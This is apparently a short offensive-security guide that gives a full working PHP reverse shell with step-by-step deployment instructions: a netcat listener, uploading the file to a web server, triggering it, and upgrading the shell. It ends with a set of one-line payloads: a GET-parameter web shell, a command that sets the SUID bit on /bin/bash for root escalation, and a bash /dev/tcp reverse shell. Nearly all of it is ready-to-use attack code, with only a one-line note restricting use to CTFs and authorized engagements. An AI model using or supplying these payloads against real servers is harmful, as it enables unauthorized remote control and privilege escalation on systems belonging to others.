# PHP Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

## Usage
Copy the PHP code block below into new file and save it.

```php
<?php
set_time_limit (0);
$VERSION = "1.0";
//Replace with your real IP
$ip = 'YOUR_IP';
//Replace with the port running netcat
$port = PORT;
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;

if (function_exists('pcntl_fork')) {
    $pid = pcntl_fork();
    if ($pid == -1) { exit(1); }
    if ($pid) { exit(0); }
    if (posix_setsid() == -1) { exit(1); }
    $daemon = 1;
}

umask(0);

$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) { exit(1); }

$descriptorspec = array(
   0 => array("pipe", "r"),
   1 => array("pipe", "w"),
   2 => array("pipe", "w")
);

$process = proc_open($shell, $descriptorspec, $pipes);
if (!is_resource($process)) { exit(1); }

stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

while (1) {
    if (feof($sock)) break;
    if (feof($pipes[1])) break;
    $read_a = array($sock, $pipes[1], $pipes[2]);
    $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);
    if (in_array($sock, $read_a)) {
        $input = fread($sock, $chunk_size);
        fwrite($pipes[0], $input);
    }
    if (in_array($pipes[1], $read_a)) {
        $input = fread($pipes[1], $chunk_size);
        fwrite($sock, $input);
    }
    if (in_array($pipes[2], $read_a)) {
        $input = fread($pipes[2], $chunk_size);
        fwrite($sock, $input);
    }
}


fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);
?>
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

Upload the saved php file to the web server and locate its storage location.

Access the file via `curl` or directly through the browser to establish the connection.

You'll be good to go after that.

If you want to upgrade to a full bash shell and the system has python installed natively run:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Add an `XTERM` entry if you like being able to clear your session of garbage.

```bash
export TERM=xterm 
```

You should now have a full reverse shell established. 

## Injection variant (privilege escalation)

When you can write to a `.php` file that gets included, or to a PHP job that runs as root, drop one of these. A web-served file runs as the web user, so use the web shell for a foothold and the SUID line only when the file runs with higher privileges.

Web shell, call it with `?c=id`, runs as the web user:

```php
<?php system($_GET['c']); ?>
```

When the PHP file runs as root:

```php
<?php system('chmod +s /bin/bash'); ?>
```

No tags, for an `eval()` sink:

```php
system('chmod +s /bin/bash');
```

Reverse shell:

```php
<?php system('bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"'); ?>
```
